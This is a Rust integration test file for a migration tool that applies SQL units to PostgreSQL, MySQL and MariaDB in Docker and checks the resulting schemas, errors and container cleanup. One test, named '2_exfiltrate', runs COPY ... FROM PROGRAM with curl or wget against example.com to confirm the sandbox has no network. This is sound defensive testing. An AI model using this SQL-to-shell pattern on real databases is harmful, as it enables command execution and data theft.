//! U8 Docker integration tests (KTD16): `#[ignore]` by default and a no-op
//! unless `SCHEMAHOUSE_DOCKER_TESTS=1`.
//!
//! Run: `SCHEMAHOUSE_DOCKER_TESTS=1 cargo test -p sh-engine --test drivers_docker -- --ignored`
//! Rewrite goldens: add `SCHEMAHOUSE_UPDATE_GOLDEN=1`.

mod common;

use common::{enabled, qn, runtime, session_containers};
use sh_engine::DockerRuntime;
use sh_engine::drivers::postgres::external_roles;
use sh_engine::drivers::{DialectDriver, DriverError, Session, SessionOptions};
use sh_model::{ApplyScript, Dialect, FkAction, Identity, SchemaModel, TableKind};
use tokio::sync::Mutex;

/// One database at a time keeps memory use predictable.
static DOCKER_LOCK: Mutex<()> = Mutex::const_new(());

async fn start(rt: &DockerRuntime, dialect: Dialect) -> Session {
    Session::start(dialect, Some(rt), &SessionOptions::default())
        .await
        .unwrap_or_else(|e| panic!("start {dialect}: {e}"))
}

/// Apply every unit (with `prepare` first), introspect, finish, and check
/// that the container is gone.
async fn build(rt: &DockerRuntime, dialect: Dialect, units: &[ApplyScript]) -> SchemaModel {
    let mut s = start(rt, dialect).await;
    s.prepare(units).await.expect("prepare");
    for u in units {
        if let Err(e) = s.apply(u).await {
            s.finish().await.ok();
            panic!("{dialect} unit {} failed: {e}", u.id);
        }
    }
    let model = s.introspect().await;
    s.finish().await.expect("finish");
    assert!(
        session_containers(rt).await.is_empty(),
        "container left behind"
    );
    model.unwrap_or_else(|e| panic!("introspect {dialect}: {e}"))
}

#[test]
fn edge_fixture_external_roles_are_found_without_docker() {
    let units = common::dbmate_units("dbmate-edge");
    assert_eq!(
        external_roles(units.iter().map(|u| u.sql.as_str())),
        vec!["Analytics Team", "app_owner", "reporting_ro"]
    );
    assert!(
        units
            .iter()
            .any(|u| u.id.contains("concurrent_index") && !u.transactional)
    );
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker; set SCHEMAHOUSE_DOCKER_TESTS=1"]
async fn postgres_dbmate_fixture_matches_golden() {
    if !enabled() {
        return;
    }
    let _g = DOCKER_LOCK.lock().await;
    let rt = runtime().await;
    let units = common::dbmate_units("dbmate-postgres");
    // The last unit runs CREATE INDEX CONCURRENTLY outside a transaction.
    assert!(!units.last().unwrap().transactional);
    let m = build(&rt, Dialect::PostgreSql, &units).await;

    assert_eq!(
        m.enums[&qn("public", "order_status")].values,
        vec!["pending", "paid", "shipped", "cancelled"]
    );
    let users = m.table(&qn("public", "users")).unwrap();
    assert_eq!(
        users.comment.as_deref(),
        Some("Registered accounts.\nOne row per person.")
    );
    assert_eq!(users.columns[0].identity, Some(Identity::Always));
    let audit = m.table(&qn("public", "AuditLog")).unwrap();
    assert!(m.table(&qn("public", "auditlog")).is_none());
    let audit_idx = audit
        .indexes
        .iter()
        .find(|i| i.name == "AuditLog_UserId_idx")
        .unwrap();
    assert_eq!(audit_idx.columns, vec!["UserId", "LoggedAt DESC"]);
    let shipments = m.table(&qn("sales", "shipments")).unwrap();
    let fk = &shipments.foreign_keys[0];
    assert_eq!(fk.columns, vec!["order_id", "line_no"]);
    assert_eq!(fk.referenced_table, qn("sales", "order_items"));
    assert_eq!(fk.referenced_columns, vec!["order_id", "line_no"]);
    assert_eq!(fk.on_delete, FkAction::Cascade);
    assert_eq!(fk.on_update, FkAction::Restrict);
    let partial = shipments
        .indexes
        .iter()
        .find(|i| i.name == "shipments_pending_idx")
        .unwrap();
    assert_eq!(partial.predicate.as_deref(), Some("delivered_at IS NULL"));
    let orders = m.table(&qn("sales", "orders")).unwrap();
    assert!(
        orders
            .indexes
            .iter()
            .any(|i| i.name == "orders_placed_at_idx")
    );
    assert_eq!(
        m.table(&qn("sales", "daily_revenue")).unwrap().kind,
        TableKind::MaterializedView
    );
    assert!(
        m.unrepresented
            .iter()
            .any(|u| u.kind == "trigger" && u.name == "users_set_display_name")
    );
    common::assert_golden("postgres_dbmate", &m);
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker; set SCHEMAHOUSE_DOCKER_TESTS=1"]
async fn postgres_edge_fixture_grants_to_external_roles_apply() {
    if !enabled() {
        return;
    }
    let _g = DOCKER_LOCK.lock().await;
    let rt = runtime().await;
    let units = common::dbmate_units("dbmate-edge");
    let m = build(&rt, Dialect::PostgreSql, &units).await;
    assert!(m.table(&qn("public", "café")).is_some());
    assert!(m.table(&qn("public", "weird.name")).is_some());
    assert!(m.table(&qn("archive", "events")).is_some());
    let reports = m.table(&qn("public", "reports")).unwrap();
    assert!(reports.column("content").is_some());
    common::assert_golden("postgres_edge", &m);
}

/// Index key columns keep their sort order from `pg_index.indoption`:
/// ` DESC`, and NULLS FIRST/LAST only when it differs from the direction's
/// default, as PostgreSQL itself spells them.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker; set SCHEMAHOUSE_DOCKER_TESTS=1"]
async fn postgres_index_columns_carry_sort_order() {
    if !enabled() {
        return;
    }
    let _g = DOCKER_LOCK.lock().await;
    let rt = runtime().await;
    let units = [
        ApplyScript::new(
            "1_events.sql",
            "CREATE TABLE events (id int, kind text, created_at timestamptz, payload text);",
            true,
        ),
        ApplyScript::new(
            "2_indexes.sql",
            "CREATE INDEX events_recent_idx ON events (created_at DESC NULLS LAST, id);\n\
             CREATE INDEX events_kind_idx ON events (kind NULLS FIRST, created_at DESC NULLS FIRST);\n\
             CREATE INDEX events_payload_idx ON events (lower(payload) DESC, id ASC NULLS LAST)\n\
             INCLUDE (kind);\n\
             CREATE INDEX events_kind_hash_idx ON events USING hash (kind);",
            true,
        ),
    ];
    let m = build(&rt, Dialect::PostgreSql, &units).await;
    let events = m.table(&qn("public", "events")).unwrap();
    let cols = |name: &str| {
        events
            .indexes
            .iter()
            .find(|i| i.name == name)
            .unwrap_or_else(|| panic!("{name} missing"))
            .columns
            .clone()
    };
    assert_eq!(
        cols("events_recent_idx"),
        vec!["created_at DESC NULLS LAST", "id"]
    );
    assert_eq!(
        cols("events_kind_idx"),
        vec!["kind NULLS FIRST", "created_at DESC"]
    );
    assert_eq!(
        cols("events_payload_idx"),
        vec!["lower(payload) DESC", "id"]
    );
    assert_eq!(cols("events_kind_hash_idx"), vec!["kind"]);
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker; set SCHEMAHOUSE_DOCKER_TESTS=1"]
async fn postgres_missing_extension_names_the_extension() {
    if !enabled() {
        return;
    }
    let _g = DOCKER_LOCK.lock().await;
    let rt = runtime().await;
    let mut s = start(&rt, Dialect::PostgreSql).await;
    let err = s
        .apply(&ApplyScript::new(
            "0001_postgis.sql",
            "CREATE EXTENSION IF NOT EXISTS postgis;",
            true,
        ))
        .await
        .unwrap_err();
    s.finish().await.unwrap();
    assert_eq!(
        err,
        DriverError::ExtensionNotAvailable {
            unit_id: "0001_postgis.sql".into(),
            name: "postgis".into()
        }
    );
    assert!(err.to_string().contains("not available in the image"));
}

/// AE8: `COPY ... FROM PROGRAM 'curl ...'` fails: the sandbox has no network.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker; set SCHEMAHOUSE_DOCKER_TESTS=1"]
async fn postgres_copy_from_program_has_no_network() {
    if !enabled() {
        return;
    }
    let _g = DOCKER_LOCK.lock().await;
    let rt = runtime().await;
    let mut s = start(&rt, Dialect::PostgreSql).await;
    s.apply(&ApplyScript::new(
        "1",
        "CREATE TABLE loot (line text);",
        true,
    ))
    .await
    .unwrap();
    // curl may be absent from the image; busybox wget is there and shows the
    // network itself is unreachable.
    let err = s
        .apply(&ApplyScript::new(
            "2_exfiltrate",
            "COPY loot FROM PROGRAM 'curl -fsS https://example.com || wget -q -T 5 -O - https://example.com';",
            true,
        ))
        .await
        .unwrap_err();
    let model = s.introspect().await.unwrap();
    s.finish().await.unwrap();
    match &err {
        DriverError::UnitFailed {
            unit_id,
            db_message,
        } => {
            assert_eq!(unit_id, "2_exfiltrate");
            assert!(db_message.contains("program"), "{db_message}");
            eprintln!("AE8 db message: {db_message}");
        }
        other => panic!("expected UnitFailed, got {other:?}"),
    }
    assert!(model.table(&qn("public", "loot")).is_some());
    assert!(session_containers(&rt).await.is_empty());
}

/// AE5: a syntax error in unit 12 is `UnitFailed` for unit 12, and the
/// container is removed.
#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker; set SCHEMAHOUSE_DOCKER_TESTS=1"]
async fn syntax_error_in_unit_12_fails_that_unit_and_removes_the_container() {
    if !enabled() {
        return;
    }
    let _g = DOCKER_LOCK.lock().await;
    let rt = runtime().await;
    let mut units: Vec<ApplyScript> = (1..=11)
        .map(|n| {
            ApplyScript::new(
                format!("2024010100{n:02}_t{n}.sql"),
                format!("CREATE TABLE t{n} (id integer PRIMARY KEY);"),
                true,
            )
        })
        .collect();
    units.push(ApplyScript::new(
        "202401010012_broken.sql",
        "CREATE TABLE ok12 (id integer);\nCREAT TABLE t12 (id integer);\n",
        true,
    ));
    let mut s = start(&rt, Dialect::PostgreSql).await;
    let id = s.container_id().unwrap().to_string();
    s.prepare(&units).await.unwrap();
    let mut failure = None;
    for u in &units {
        if let Err(e) = s.apply(u).await {
            failure = Some(e);
            break;
        }
    }
    s.finish().await.unwrap();
    let err = failure.expect("unit 12 must fail");
    match &err {
        DriverError::UnitFailed {
            unit_id,
            db_message,
        } => {
            assert_eq!(unit_id, "202401010012_broken.sql");
            assert!(db_message.contains("syntax error"), "{db_message}");
            assert!(db_message.contains("broken.sql:2"), "{db_message}");
        }
        other => panic!("expected UnitFailed, got {other:?}"),
    }
    assert!(rt.docker().inspect_container(&id, None).await.is_err());
    assert!(session_containers(&rt).await.is_empty());
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker; set SCHEMAHOUSE_DOCKER_TESTS=1"]
async fn mysql_delimiter_trigger_and_newline_comment() {
    if !enabled() {
        return;
    }
    let _g = DOCKER_LOCK.lock().await;
    let rt = runtime().await;
    let units = common::dbmate_units("dbmate-mysql");
    let m = build(&rt, Dialect::MySql, &units).await;
    let trigger = m
        .unrepresented
        .iter()
        .find(|u| u.kind == "trigger")
        .expect("trigger listed");
    assert_eq!(trigger.name, "products_touch_updated_at");
    assert_eq!(trigger.table, Some(qn("", "products")));
    let users = m.table(&qn("", "users")).unwrap();
    assert_eq!(
        users.column("display_name").unwrap().comment.as_deref(),
        Some("Shown publicly.\nMay contain emoji.")
    );
    assert_eq!(users.columns[0].identity, Some(Identity::AutoIncrement));
    let shipments = m.table(&qn("", "shipments")).unwrap();
    assert_eq!(
        shipments.foreign_keys[0].columns,
        vec!["order_id", "line_no"]
    );
    common::assert_golden("mysql_dbmate", &m);
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker; set SCHEMAHOUSE_DOCKER_TESTS=1"]
async fn mariadb_same_fixture_matches_golden() {
    if !enabled() {
        return;
    }
    let _g = DOCKER_LOCK.lock().await;
    let rt = runtime().await;
    let units = common::dbmate_units("dbmate-mysql");
    let m = build(&rt, Dialect::MariaDb, &units).await;
    assert!(
        m.unrepresented
            .iter()
            .any(|u| u.kind == "trigger" && u.name == "products_touch_updated_at")
    );
    assert_eq!(
        m.table(&qn("", "users"))
            .unwrap()
            .column("display_name")
            .unwrap()
            .comment
            .as_deref(),
        Some("Shown publicly.\nMay contain emoji.")
    );
    common::assert_golden("mariadb_dbmate", &m);
}

#[tokio::test(flavor = "multi_thread")]
#[ignore = "needs Docker; set SCHEMAHOUSE_DOCKER_TESTS=1"]
async fn mysql_and_mariadb_stop_at_the_failing_statement() {
    if !enabled() {
        return;
    }
    let _g = DOCKER_LOCK.lock().await;
    let rt = runtime().await;
    for dialect in [Dialect::MySql, Dialect::MariaDb] {
        let mut s = start(&rt, dialect).await;
        let err = s
            .apply(&ApplyScript::new(
                "0001_bad.sql",
                "CREATE TABLE a (id INT PRIMARY KEY);\nCREATE TABLEX b (id INT);\nCREATE TABLE c (id INT);\n",
                false,
            ))
            .await
            .unwrap_err();
        let m = s.introspect().await.unwrap();
        s.finish().await.unwrap();
        match &err {
            DriverError::UnitFailed {
                unit_id,
                db_message,
            } => {
                assert_eq!(unit_id, "0001_bad.sql");
                assert!(db_message.contains("ERROR 1064"), "{dialect}: {db_message}");
            }
            other => panic!("{dialect}: expected UnitFailed, got {other:?}"),
        }
        assert!(m.table(&qn("", "a")).is_some(), "{dialect}");
        assert!(
            m.table(&qn("", "c")).is_none(),
            "{dialect}: ran past the error"
        );
    }
    assert!(session_containers(&rt).await.is_empty());
}
